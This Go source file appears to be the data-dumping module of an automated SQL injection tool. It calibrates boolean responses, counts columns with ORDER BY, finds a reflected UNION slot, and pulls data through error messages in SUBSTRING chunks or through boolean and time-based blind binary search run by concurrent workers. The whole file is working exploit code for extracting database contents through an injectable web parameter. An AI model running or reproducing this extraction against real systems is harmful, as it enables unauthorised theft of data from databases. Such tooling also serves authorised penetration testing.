package dump

import (
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/fecailabs/seep/internal/detect"
	"github.com/fecailabs/seep/internal/httpx"
	"github.com/fecailabs/seep/internal/payload"
	"github.com/fecailabs/seep/internal/signature"
)

const (
	stratUnion = iota
	stratError
	stratBoolean
	stratTime
)

const maxLength = 1 << 16

type Point interface {
	Request(value string) (*httpx.Response, error)
	Base() string
}

type Session struct {
	point    Point
	base     string
	prefix   string
	comment  string
	dialect  Dialect
	strategy int
	seconds  int
	columns  int
	reflect  int
	trueRef  string
	falseRef string
	noise    float64
	mark     string
	errMark  string
	workers  int
}

func (s *Session) send(suffix string) (*httpx.Response, error) {
	return s.point.Request(s.base + suffix)
}

func (s *Session) normalized(suffix string, response *httpx.Response) string {
	return detect.Normalize(response.Body, s.base+suffix)
}

func (s *Session) truth(cond string) bool {
	switch s.strategy {
	case stratTime:
		suffix := s.prefix + s.dialect.TimeGate(cond, s.seconds) + " " + s.comment
		response, err := s.send(suffix)
		if err != nil {
			return false
		}
		threshold := time.Duration(s.seconds) * time.Second * 4 / 5
		return response.Elapsed >= threshold
	default:
		suffix := s.prefix + " AND " + cond + " " + s.comment
		response, err := s.send(suffix)
		if err != nil {
			return false
		}
		if signature.Match(response.Body) != "" {
			return false
		}
		body := s.normalized(suffix, response)
		return detect.Similarity(body, s.trueRef) >= detect.Similarity(body, s.falseRef)
	}
}

func (s *Session) Fetch(expr string) (string, bool) {
	switch s.strategy {
	case stratUnion:
		return s.fetchUnion(expr)
	case stratError:
		return s.fetchError(expr)
	default:
		return s.fetchBlind(expr)
	}
}

func (s *Session) fetchUnion(expr string) (string, bool) {
	slots := make([]string, s.columns)
	for index := range slots {
		slots[index] = "NULL"
	}
	slots[s.reflect] = s.dialect.Wrap(s.mark, expr)
	suffix := s.prefix + " UNION SELECT " + strings.Join(slots, ",") + " " + s.comment
	response, err := s.send(suffix)
	if err != nil {
		return "", false
	}
	if signature.Match(response.Body) != "" {
		return "", false
	}
	return between(response.Body, s.mark, s.mark)
}

func (s *Session) fetchError(expr string) (string, bool) {
	if s.dialect.ErrorKind == errorExtractvalue {
		var builder strings.Builder
		for pos := 1; ; pos += 24 {
			chunkExpr := "SUBSTRING((" + expr + ")," + strconv.Itoa(pos) + ",24)"
			response, err := s.send(s.prefix + s.dialect.ErrorExpr(s.errMark, chunkExpr) + " " + s.comment)
			if err != nil {
				return "", false
			}
			chunk, ok := afterMarker(response.Body, s.errMark)
			if !ok {
				if pos == 1 {
					return "", false
				}
				break
			}
			builder.WriteString(chunk)
			if len(chunk) < 24 {
				break
			}
		}
		return builder.String(), true
	}
	response, err := s.send(s.prefix + s.dialect.ErrorExpr(s.errMark, expr) + " " + s.comment)
	if err != nil {
		return "", false
	}
	return afterMarker(response.Body, s.errMark)
}

func (s *Session) fetchBlind(expr string) (string, bool) {
	length := s.length(expr)
	if length < 0 {
		return "", false
	}
	if length == 0 {
		return "", true
	}
	runes := make([]byte, length)
	workers := s.workers
	if workers < 1 {
		workers = 1
	}
	semaphore := make(chan struct{}, workers)
	var group sync.WaitGroup
	var failed bool
	var mutex sync.Mutex
	for position := 1; position <= length; position++ {
		group.Add(1)
		semaphore <- struct{}{}
		go func(pos int) {
			defer group.Done()
			defer func() { <-semaphore }()
			code := s.character(expr, pos)
			if code < 0 {
				mutex.Lock()
				failed = true
				mutex.Unlock()
				return
			}
			runes[pos-1] = byte(code)
		}(position)
	}
	group.Wait()
	if failed {
		return "", false
	}
	return string(runes), true
}

func (s *Session) length(expr string) int {
	target := s.dialect.Length(expr)
	if !s.truth(target + ">0") {
		if s.truth(target + "=0") {
			return 0
		}
		return -1
	}
	low, high := 1, 1
	for s.truth(target + ">" + strconv.Itoa(high)) {
		high *= 2
		if high > maxLength {
			return -1
		}
	}
	for low < high {
		mid := (low + high) / 2
		if s.truth(target + ">" + strconv.Itoa(mid)) {
			low = mid + 1
		} else {
			high = mid
		}
	}
	return low
}

func (s *Session) character(expr string, pos int) int {
	probe := s.dialect.Ascii(expr, pos)
	low, high := 0, 255
	for low < high {
		mid := (low + high) / 2
		if s.truth(probe + ">" + strconv.Itoa(mid)) {
			low = mid + 1
		} else {
			high = mid
		}
	}
	return low
}

func (s *Session) calibrate() bool {
	first, err := s.send("")
	if err != nil {
		return false
	}
	second, err := s.send("")
	if err != nil {
		return false
	}
	s.noise = detect.Similarity(
		detect.Normalize(first.Body, s.base),
		detect.Normalize(second.Body, s.base),
	)
	baseNorm := detect.Normalize(first.Body, s.base)
	value := strconv.Itoa(1000 + len(first.Body)%6000)
	other := strconv.Itoa(2000 + len(first.Body)%6000)
	for _, prefix := range payload.Prefixes() {
		for _, comment := range payload.Comments() {
			trueSuffix := prefix + " AND " + value + "=" + value + " " + comment
			falseSuffix := prefix + " AND " + value + "=" + other + " " + comment
			trueResp, err := s.send(trueSuffix)
			if err != nil {
				continue
			}
			falseResp, err := s.send(falseSuffix)
			if err != nil {
				continue
			}
			trueBody := s.normalized(trueSuffix, trueResp)
			falseBody := s.normalized(falseSuffix, falseResp)
			trueFalse := detect.Similarity(trueBody, falseBody)
			trueBase := detect.Similarity(trueBody, baseNorm)
			falseBase := detect.Similarity(falseBody, baseNorm)
			if trueFalse < s.noise-0.04 && trueBase > falseBase {
				s.prefix = prefix
				s.comment = comment
				s.trueRef = trueBody
				s.falseRef = falseBody
				return true
			}
		}
	}
	return false
}

func (s *Session) fingerprintBlind() bool {
	for _, candidate := range dialects() {
		s.dialect = candidate
		if s.truth(candidate.Fingerprint) {
			return true
		}
	}
	s.dialect = Dialect{}
	return false
}

func (s *Session) establishUnion() bool {
	for _, prefix := range payload.Prefixes() {
		reference, err := s.send(prefix + " ORDER BY 1 " + firstComment())
		if err != nil || signature.Match(reference.Body) != "" {
			continue
		}
		count := 0
		for column := 2; column <= 20; column++ {
			response, err := s.send(prefix + " ORDER BY " + strconv.Itoa(column) + " " + firstComment())
			if err != nil {
				break
			}
			if signature.Match(response.Body) != "" || detect.Similarity(response.Body, reference.Body) < 0.9 {
				count = column - 1
				break
			}
		}
		if count < 1 {
			continue
		}
		for slot := 0; slot < count; slot++ {
			slots := make([]string, count)
			for index := range slots {
				slots[index] = "NULL"
			}
			slots[slot] = quoteSingle(s.mark)
			response, err := s.send(prefix + " UNION SELECT " + strings.Join(slots, ",") + " " + firstComment())
			if err != nil {
				continue
			}
			if signature.Match(response.Body) == "" && strings.Contains(response.Body, s.mark) {
				s.prefix = prefix
				s.comment = firstComment()
				s.columns = count
				s.reflect = slot
				return true
			}
		}
	}
	return false
}

func (s *Session) establishError() bool {
	if !s.dialect.HasError || s.dialect.ErrorExpr == nil {
		return false
	}
	prefixes := payload.Prefixes()
	if s.prefix != "" {
		prefixes = append([]string{s.prefix}, prefixes...)
	}
	for _, prefix := range prefixes {
		suffix := prefix + s.dialect.ErrorExpr(s.errMark, quoteSingle(s.mark)) + " " + firstComment()
		response, err := s.send(suffix)
		if err != nil {
			continue
		}
		if captured, ok := afterMarker(response.Body, s.errMark); ok && strings.HasPrefix(captured, s.mark) {
			s.prefix = prefix
			s.comment = firstComment()
			return true
		}
	}
	return false
}

func firstComment() string {
	comments := payload.Comments()
	if len(comments) == 0 {
		return "-- -"
	}
	return comments[0]
}

func between(body, left, right string) (string, bool) {
	start := strings.Index(body, left)
	if start < 0 {
		return "", false
	}
	start += len(left)
	end := strings.Index(body[start:], right)
	if end < 0 {
		return "", false
	}
	return body[start : start+end], true
}

func afterMarker(body, marker string) (string, bool) {
	index := strings.Index(body, marker)
	if index < 0 {
		return "", false
	}
	rest := body[index+len(marker):]
	if end := strings.IndexAny(rest, "'\"<"); end >= 0 {
		rest = rest[:end]
	}
	return rest, true
}
